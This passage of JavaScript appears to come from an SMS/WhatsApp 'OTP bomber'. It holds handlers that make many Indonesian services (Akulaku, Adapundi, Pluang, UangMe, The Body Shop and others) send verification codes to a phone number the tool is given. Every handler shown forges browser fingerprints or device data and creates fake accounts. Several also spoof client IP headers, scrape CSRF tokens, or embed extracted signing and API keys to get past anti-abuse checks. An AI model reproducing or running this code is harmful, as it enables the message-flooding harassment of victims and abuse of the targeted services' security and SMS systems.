                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest'
                        },
                        body: registerForm.toString()
                    });

                    const registerData = await registerResp.json();

                    if (registerData?.MessageKey !== 'OTPRequired') {
                        return registerResp;
                    }

                    const otpForm = new URLSearchParams();
                    otpForm.append('destination', formattedPhone);
                    otpForm.append('otpLength', '6');
                    otpForm.append('emailAddress', randomEmail);
                    otpForm.append('recipientName', randomName);

                    return fetchApi('https://onebean.id/services/identity/requestOTP', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://onebean.id',
                            'referer': 'https://onebean.id/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'x-sat': xsat
                        },
                        body: otpForm.toString()
                    });
                }, (data) => data?.IsSuccess === true)
            },

            // ADAPUNDI
            {
                name: 'ADAPUNDI',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('0')) {
                        formattedPhone = '62' + raw.substring(1);
                    } else if (raw.startsWith('62')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '62' + raw;
                    }

                    const key = CryptoJS.enc.Utf8.parse('132dec03admef1b6e75'.substring(0, 8));
                    const iv = CryptoJS.lib.WordArray.create([0x12345678, 0x90abcdef]);

                    const encrypted = CryptoJS.DES.encrypt(formattedPhone, key, {
                        iv: iv,
                        mode: CryptoJS.mode.CBC,
                        padding: CryptoJS.pad.Pkcs7
                    });
                    const encryptedMobile = encrypted.toString();

                    const timestamp = Date.now().toString();
                    const secret = 'bwutzZDFb5ZjyA9W';
                    const hmac = CryptoJS.HmacSHA256(`timestampx=${timestamp}`, secret);
                    const signature = CryptoJS.enc.Base64.stringify(hmac);


                    const mainResp = await fetchApi('https://h5ovo02.adapundi.com/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'user-agent': profile.userAgent
                        }
                    });

                    let cookieJar = '';
                    cookieJar = parseCookies(mainResp, cookieJar, false);

                    return fetchApi('https://ap-api.adapundi.com/message/sms/verification-code/v2', {
                        method: 'POST',
                        headers: {
                            'authority': 'ap-api.adapundi.com',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://h5ovo02.adapundi.com',
                            'referer': 'https://h5ovo02.adapundi.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'signature': signature,
                            'timestampx': timestamp,
                            'user-agent': profile.userAgent,
                            'x-channel1': 'Diversion',
                            'x-channel2': 'h5OVO02',
                            'x-platform': 'H5',
                            'ys-platform-name': 'H5',
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            changeScenario: '',
                            mobile: encryptedMobile,
                            triggerName: 'REGISTER',
                            voiceFlag: false,
                            sendType: 'WHATS_APPS'
                        })
                    });
                }, (data) => data?.success === true || data?.code === '0')
            },

            // THE BODY SHOP
            {
                name: 'THE BODY SHOP',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let phoneDisplay;
                    if (raw.startsWith('62')) {
                        phoneDisplay = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        phoneDisplay = raw;
                    } else {
                        phoneDisplay = '0' + raw;
                    }


                    const baseHeaders = {
                        'accept': 'application/json, text/plain, */*',
                        'accept-language': getRandomAcceptLanguage(),
                        'channel': 'web',
                        'content-type': 'application/json',
                        'origin': 'https://www.thebodyshop.co.id',
                        'referer': 'https://www.thebodyshop.co.id/',
                        'sec-ch-ua': profile.secChUa,
                        'sec-ch-ua-mobile': profile.secChUaMobile,
                        'sec-ch-ua-platform': profile.secChUaPlatform,
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'same-site',
                        'user-agent': profile.userAgent
                    };

                    await fetchApi('https://ms-api.thebodyshop.co.id/users/v1/user/identify', {
                        method: 'POST',
                        headers: baseHeaders,
                        body: JSON.stringify({ identifier: phoneDisplay })
                    });

                    await fetchApi('https://ms-api.thebodyshop.co.id/users/v1/otp/types', {
                        method: 'POST',
                        headers: baseHeaders,
                        body: JSON.stringify({ identifier: phoneDisplay })
                    });

                    return fetchApi('https://ms-api.thebodyshop.co.id/users/v1/otp/request', {
                        method: 'POST',
                        headers: baseHeaders,
                        body: JSON.stringify({ identifier: phoneDisplay, otpType: 'WA' })
                    });
                }, (data) => data?.statusCode === 201)
            },

            // BELANJA PASTI
            {
                name: 'BELANJA PASTI',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }


                    return fetchApi('https://topupservice.belanjapasti.com/v2/auth/send-otp', {
                        method: 'POST',
                        headers: {
                            'authority': 'topupservice.belanjapasti.com',
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://topup.ebelanja.id',
                            'referer': 'https://topup.ebelanja.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'cross-site',
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({ phone: formattedPhone })
                    });
                }, (data) => data?.success === true)
            },

            // BINTANG
            {
                name: 'BINTANG',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let phoneRaw;
                    if (raw.startsWith('0')) {
                        phoneRaw = '62' + raw.substring(1);
                    } else if (raw.startsWith('62')) {
                        phoneRaw = raw;
                    } else {
                        phoneRaw = '62' + raw;
                    }

                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getResp = await fetchApi('https://bintangsupermarket.com/signup', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://bintangsupermarket.com/login',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'same-origin',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    return fetchApi(`https://bintangsupermarket.com/signup/simple_send_otp_whatsapp?id=${phoneRaw}`, {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': `https://bintangsupermarket.com/signup/verifikasi/phone?id=${phoneRaw}`,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'same-origin',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        redirect: 'follow'
                    });
                }, (data, response) => {
                    return response?.url?.includes('input_otp') || [200, 302, 303].includes(response?.status);
                })
            },

            // STARLITE
            {
                name: 'STARLITE',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let phoneRaw;
                    if (raw.startsWith('62')) {
                        phoneRaw = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        phoneRaw = raw;
                    } else {
                        phoneRaw = '0' + raw;
                    }

                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getResp = await fetchApi('https://starliteindonesia.com/?register=active', {
                        headers: {
                            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Connection': 'keep-alive',
                            'Referer': 'https://www.google.com/',
                            'Sec-Fetch-Dest': 'document',
                            'Sec-Fetch-Mode': 'navigate',
                            'Sec-Fetch-Site': 'cross-site',
                            'Sec-Fetch-User': '?1',
                            'Upgrade-Insecure-Requests': '1',
                            'User-Agent': profile.userAgent,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform
                        }
                    });
                    updateCookies(getResp);

                    const baseHeaders = {
                        'Accept': 'application/json, text/plain, */*',
                        'Accept-Language': getRandomAcceptLanguage(),
                        'Connection': 'keep-alive',
                        'Content-Type': 'application/json',
                        'Origin': 'https://starliteindonesia.com',
                        'Referer': 'https://starliteindonesia.com/?register=active',
                        'Sec-Fetch-Dest': 'empty',
                        'Sec-Fetch-Mode': 'cors',
                        'Sec-Fetch-Site': 'same-origin',
                        'User-Agent': profile.userAgent,
                        'sec-ch-ua': profile.secChUa,
                        'sec-ch-ua-mobile': profile.secChUaMobile,
                        'sec-ch-ua-platform': profile.secChUaPlatform,
                        'x-api-key': '280999!FTTH',
                        'cookie': cookieJar
                    };

                    await fetchApi('https://starliteindonesia.com/api/customer-registration/check-mgm-sahabat', {
                        method: 'POST',
                        headers: baseHeaders,
                        body: JSON.stringify({ phone_number: phoneRaw, referral_code: null })
                    });

                    return fetchApi('https://starliteindonesia.com/api/customer-registration/phone-otp/request', {
                        method: 'POST',
                        headers: baseHeaders,
                        body: JSON.stringify({ phone_number: phoneRaw })
                    });
                }, (data, response) => response?.status === 201)
            },

            // SARINAH (2)
            {
                name: 'SARINAH',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let phoneDisplay;
                    if (raw.startsWith('62')) {
                        phoneDisplay = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        phoneDisplay = raw;
                    } else {
                        phoneDisplay = '0' + raw;
                    }


                    const baseHeaders = {
                        'accept': 'application/json, text/plain, */*',
                        'accept-language': getRandomAcceptLanguage(),
                        'origin': 'https://www.sarinahclub.id',
                        'referer': 'https://www.sarinahclub.id/register',
                        'sec-ch-ua': profile.secChUa,
                        'sec-ch-ua-mobile': profile.secChUaMobile,
                        'sec-ch-ua-platform': profile.secChUaPlatform,
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'cross-site',
                        'user-agent': profile.userAgent
                    };

                    await fetchApi(`https://api.sarinah.vernoss.io/v1/auth/register/availability/${phoneDisplay}`, {
                        method: 'POST',
                        headers: baseHeaders
                    });

                    return fetchApi('https://api.sarinah.vernoss.io/v1/auth/request_otp', {
                        method: 'POST',
                        headers: {
                            ...baseHeaders,
                            'content-type': 'application/json',
                            'Referer': `https://www.sarinahclub.id/register?phone=${phoneDisplay}&type=REGISTER`,
                            'Referrer-Policy': 'no-referrer-when-downgrade'
                        },
                        body: JSON.stringify({
                            connection: 'WHATSAPP',
                            target: phoneDisplay,
                            type: 'REGISTER'
                        })
                    });
                }, (data) => data?.status === '00')
            },
        ],

        // Mode Sms
        // ------------------------------------------------
        sms: [

            // AKULAKU
            {
                name: 'AKULAKU',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);

                    const formattedPhone = raw;

                    const randomStr = Array.from({ length: 10 }, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const randomEmail = `user${randomStr}@gmail.com`;

                    const deviceId = Array.from({ length: 32 }, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');
                    const deviceUuid = `${Date.now()}-${Math.floor(Math.random() * 900000 + 100000)}-${require('crypto').randomUUID()}`;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const baseHeaders = {
                        'accept': 'application/json, text/plain, */*',
                        'accept-language': getRandomAcceptLanguage(),
                        'content-type': 'application/json;charset=UTF-8',
                        'country-id': '1',
                        'language-id': '123',
                        'origin': 'https://ec-vendor.akulaku.com',
                        'referer': 'https://ec-vendor.akulaku.com/ec-vendor/registry?accountType=2&countryId=1',
                        'sec-ch-ua': profile.secChUa,
                        'sec-ch-ua-mobile': profile.secChUaMobile,
                        'sec-ch-ua-platform': profile.secChUaPlatform,
                        'sec-fetch-dest': 'empty',
                        'sec-fetch-mode': 'cors',
                        'sec-fetch-site': 'same-origin',
                        'user-agent': profile.userAgent
                    };

                    const initResp = await fetchApi('https://ec-vendor.akulaku.com/ec-vendor/registry?accountType=2&countryId=1', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'none',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(initResp);

                    const reportData = {
                        web: {
                            device_type: 6,
                            app_brand: 'am',
                            app_id: '001',
                            adjust_id: '',
                            google_adid: '',
                            device_id: deviceId,
                            sm_device_id: '',
                            sdk_version: '1.7.5',
                            color_depth: 24,
                            device_memory: 2,
                            pixel_ration: 1.600000023841858,
                            device_uuid: deviceUuid,
                            os: 'Android',
                            cpu_class: '',
                            fonts_flash: 'flash not installed',
                            audio: 124.08075643483608,
                            eth_ip: '10.5.58.56',
                            longitude: 0,
                            latitude: 0,
                            time_zone_offset: -420,
                            time_zone: 'Asia/Jakarta',
                            language: 'id-ID',
                            user_agent: profile.userAgent,
                            plugins: '',
                            platform: 'Linux armv8l',
                            hardware_concurrency: 8,
                            is_move: 1,
                            web_driver: 'undefined',
                            session_storage: 1,
                            local_storage: 1,
                            indexed_db: 1,
                            add_behavior: 0,
                            open_database: 1,
                            ad_block: 0,
                            has_lied_languages: 0,
                            has_lied_resolution: 0,
                            has_lied_os: 0,
                            has_lied_browser: 0,
                            touch_support: 1,
                            do_not_track: 0,
                            screen_resolution: [450, 1000],
                            available_screen_resolution: [450, 1000]
                        }
                    };

                    const securityResp = await fetchApi('https://ec-vendor.akulaku.com/bapi/risk-security/public/obtain/check/securityVerification', {
                        method: 'POST',
                        headers: {
                            ...baseHeaders,
                            'device-id': deviceId,
                            'deviceuuid': deviceUuid,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            type: 1003,
                            smDeviceId: '',
                            email: randomEmail,
                            vendorPhoneNumber: formattedPhone,
                            reportData: JSON.stringify(reportData)
                        })
                    });
                    updateCookies(securityResp);

                    const securityData = await securityResp.json();
                    const operationId = securityData?.data?.operationId;
                    if (!operationId) return securityResp;

                    return fetchApi('https://ec-vendor.akulaku.com/bapi/vendor/public/secure/sendSms', {
                        method: 'POST',
                        headers: {
                            ...baseHeaders,
                            'device-time-zone': '7',
                            'deviceuuid': deviceUuid,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            typeId: 6,
                            country: '1',
                            phoneNumber: formattedPhone,
                            operationId: operationId,
                            email: randomEmail
                        })
                    });
                }, (data) => data?.success === true)
            },

            // UATAS
            {
                name: 'UATAS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    if (!raw.startsWith('0')) raw = '0' + raw;
                    const phone = raw;


                    const KEY = '5JkPzCacn1Qj9cAl';
                    const IV = Buffer.alloc(16);

                    const TS = Date.now();
                    const params = { mobile: phone, time_stamp: TS };

                    const cipher = require('crypto').createCipheriv('aes-128-cbc', Buffer.from(KEY, 'utf8'), IV);
                    let encrypted = cipher.update(JSON.stringify(params), 'utf8', 'base64');
                    encrypted += cipher.final('base64');

                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const homeResp = await fetchApi('https://uatas.id/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(homeResp);

                    return fetchApi('https://uatas.id/delapi/web/passport/sendphonecode', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'content-type': 'application/json',
                            'origin': 'https://uatas.id',
                            'referer': 'https://uatas.id/h5/gml/',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            uid: '0',
                            ticket: '0',
                            sec_level: '2',
                            package_name: 'uatas',
                            m_id: '10',
                            data: encrypted,
                            version: '1.0.0'
                        })
                    });
                }, (data) => data?.code === 0)
            },

            // MOTORKUX
            {
                name: 'MOTORKUX',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);

                    const formattedPhone = raw;

                    const randomStr = Array.from({ length: 8 }, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const email = `user${randomStr}@gmail.com`;
                    const firstName = `user${Math.floor(Math.random() * 900 + 100)}`;
                    const password = `Xvision${Math.floor(Math.random() * 900 + 100)}@`;
                    const passwordB64 = Buffer.from(password).toString('base64');


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const pageUrl = 'https://www.motorkux.id/register';

                    const initResp = await fetchApi(pageUrl, {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'referer': 'https://www.motorkux.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'same-origin',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(initResp);

                    const html = await initResp.text();

                    let csrfToken = null;
                    let match = html.match(/<input[^>]*name=["']CSRFToken["'][^>]*value=["']([^"']+)["']/);
                    if (match) csrfToken = match[1];
                    if (!csrfToken) {
                        match = html.match(/<meta[^>]*name=["']csrf-token["'][^>]*content=["']([^"']+)["']/);
                        if (match) csrfToken = match[1];
                    }
                    if (!csrfToken) {
                        match = html.match(/ACC\.config\.CSRFToken\s*=\s*['"]([^'"]+)['"]/);
                        if (match) csrfToken = match[1];
                    }
                    if (!csrfToken) return initResp;

                    const regResp = await fetchApi(pageUrl, {
                        method: 'POST',
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://www.motorkux.id',
                            'referer': pageUrl,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'same-origin',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            firstName: firstName,
                            countryCode: '+62',
                            phoneNumber: formattedPhone,
                            email: email,
                            marketingConsentGiven: 'true',
                            _marketingConsentGiven: 'on',
                            termsCheck: 'true',
                            _termsCheck: 'on',
                            checkPwd: passwordB64,
                            pwd: passwordB64,
                            googleToken: '',
                            facebookToken: '',
                            googleId: '',
                            facebookId: '',
                            facebookEmail: '',
                            googleEmail: '',
                            CSRFToken: csrfToken
                        }).toString()
                    });
                    updateCookies(regResp);

                    return fetchApi('https://www.motorkux.id/otp', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'referer': pageUrl,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'same-origin',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        }
                    });
                }, (data, response) => {
                    if (response?.status === 200) {
                        if (data?.includes?.('otp-page-container') || data?.includes?.('Masukkan Nomor OTP')) return true;
                    }
                    return false;
                })
            },

            // PLUANG SMS
            {
                name: 'PLUANG SMS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone, phoneForSig;
                    if (raw.startsWith('62')) {
                        formattedPhone = '+' + raw;
                        phoneForSig = raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = '+62' + raw.substring(1);
                        phoneForSig = raw.substring(1);
                    } else {
                        formattedPhone = '+62' + raw;
                        phoneForSig = raw;
                    }

                    const requestId = 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });
                    const deviceId = 'web-' + 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    });
                    const firebaseId = String(parseInt('xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    }).replace(/-/g, '').substring(0, 10), 16)) + '.' + String(parseInt('xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
                        const r = Math.random() * 16 | 0;
                        return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                    }).replace(/-/g, '').substring(0, 10), 16));

                    const randomStr = Array.from({length: 8}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const email = `user${randomStr}@gmail.com`;
                    const name = 'user' + Array.from({length: 5}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');

                    const staticKey = '952Smyxue8SUDjoneqH3';
                    const rawString = `v3/user/signup/phone+62${phoneForSig}IDR${staticKey}`;
                    const signature = require('crypto').createHash('sha256').update(rawString).digest('hex');

                    return fetchApi('https://api-pluang.pluang.com/api/v3/user/signup/phone', {
                        method: 'POST',
                        headers: {
                            'authority': 'api-pluang.pluang.com',
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': 'id-ID,id;q=0.9,en-US;q=0.8,en;q=0.7',
                            'content-type': 'application/json',
                            'origin': 'https://trade.pluang.com',
                            'referer': 'https://trade.pluang.com/',
                            'sec-ch-ua': '"Chromium";v="107", "Not=A?Brand";v="24"',
                            'sec-ch-ua-mobile': '?1',
                            'sec-ch-ua-platform': '"Android"',
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-site',
                            'user-agent': 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36',
                            'x-device-id': deviceId,
                            'x-firebase-app-instance-id': firebaseId,
                            'x-language-code': 'id',
                            'x-platform': 'desktop-web',
                            'x-request-id': requestId
                        },
                        body: JSON.stringify({
                            name: name,
                            email: email,
                            phone: formattedPhone,
                            signature: signature,
                            referral: '',
                            messageMedium: 'MASKING_SMS'
                        })
                    });
                }, (data) => data?.statusCode === 200)
            },

            // SPAYCI
            {
                name: 'SPAYCI',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (raw.startsWith('+62')) raw = raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const formattedPhone = '+' + raw;
                    const apiKey = 'pk_c72a7c0d61d3842d148d2ddf7cc3641903308a738ace3440bfe2698506f66b4e';

                    return fetchApi('https://devapi.spayci.com/store/auth/send-otp', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://www.spayci.com',
                            'referer': 'https://www.spayci.com/',
                            'sec-ch-ua': '"Google Chrome";v="147", "Not?A_Brand";v="99", "Chromium";v="147"',
                            'sec-ch-ua-mobile': '?1',
                            'sec-ch-ua-platform': '"Android"',
                            'user-agent': profile.userAgent,
                            'x-publishable-api-key': apiKey
                        },
                        body: JSON.stringify({
                            phone: formattedPhone
                        })
                    });
                }, (data, response) => {
                    if (data?.success === true) return true;
                    if (response?.status === 200) return true;
                    return false;
                })
            },

            // UANGME SMS
            {
                name: 'UANGME SMS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    if (raw.startsWith('0')) raw = raw.substring(1);

                    const randomIP = () => `${Math.floor(Math.random()*255)+1}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}.${Math.floor(Math.random()*255)}`;
                    const randomXFF = () => {
                        const count = Math.floor(Math.random() * 3) + 1;
                        const ips = [];
                        for (let i = 0; i < count; i++) ips.push(randomIP());
                        return ips.join(', ');
                    };

                    const spoofIP = randomIP();
                    const xff = randomXFF();

                    const uaList = [
                        'Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
                        'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.6045.163 Mobile Safari/537.36',
                        'Mozilla/5.0 (Linux; Android 12; SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.5993.111 Mobile Safari/537.36',
                        'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
                        'Mozilla/5.0 (Linux; Android 13; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.6045.163 Mobile Safari/537.36'
                    ];
                    const randomUa = uaList[Math.floor(Math.random() * uaList.length)];

                    const randomCookie = `_ga=GA1.1.${Math.floor(Math.random() * 9000000000) + 1000000000}.${Math.floor(Date.now() / 1000)}`;

                    return fetchApi(`https://h5.uangme.id/api/v2/sms_code?send_type=sms&phone=${raw}&scene_type=login`, {
                        method: 'GET',
                        headers: {
                            'Host': 'h5.uangme.id',
                            'sec-ch-ua': `"Google Chrome";v="${Math.floor(Math.random() * 9) + 140}", "Not.A/Brand";v="8", "Chromium";v="${Math.floor(Math.random() * 9) + 140}"`,
                            'sec-ch-ua-mobile': '?1',
                            'sec-ch-ua-platform': '"Android"',
                            'DNT': '1',
                            'User-Agent': randomUa,
                            'Accept': 'application/json, text/plain, */*',
                            'Origin': 'https://h5.uangme.id',
                            'Referer': 'https://h5.uangme.id/login/main',
                            'Accept-Encoding': 'gzip, deflate, br',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'app_version': String(Math.floor(Math.random() * 900000) + 100000),
                            'lan': 'id-ID',
                            'os': String(Math.floor(Math.random() * 5) + 1),
                            'Cookie': randomCookie,
                            'X-Forwarded-For': xff,
                            'X-Real-IP': spoofIP,
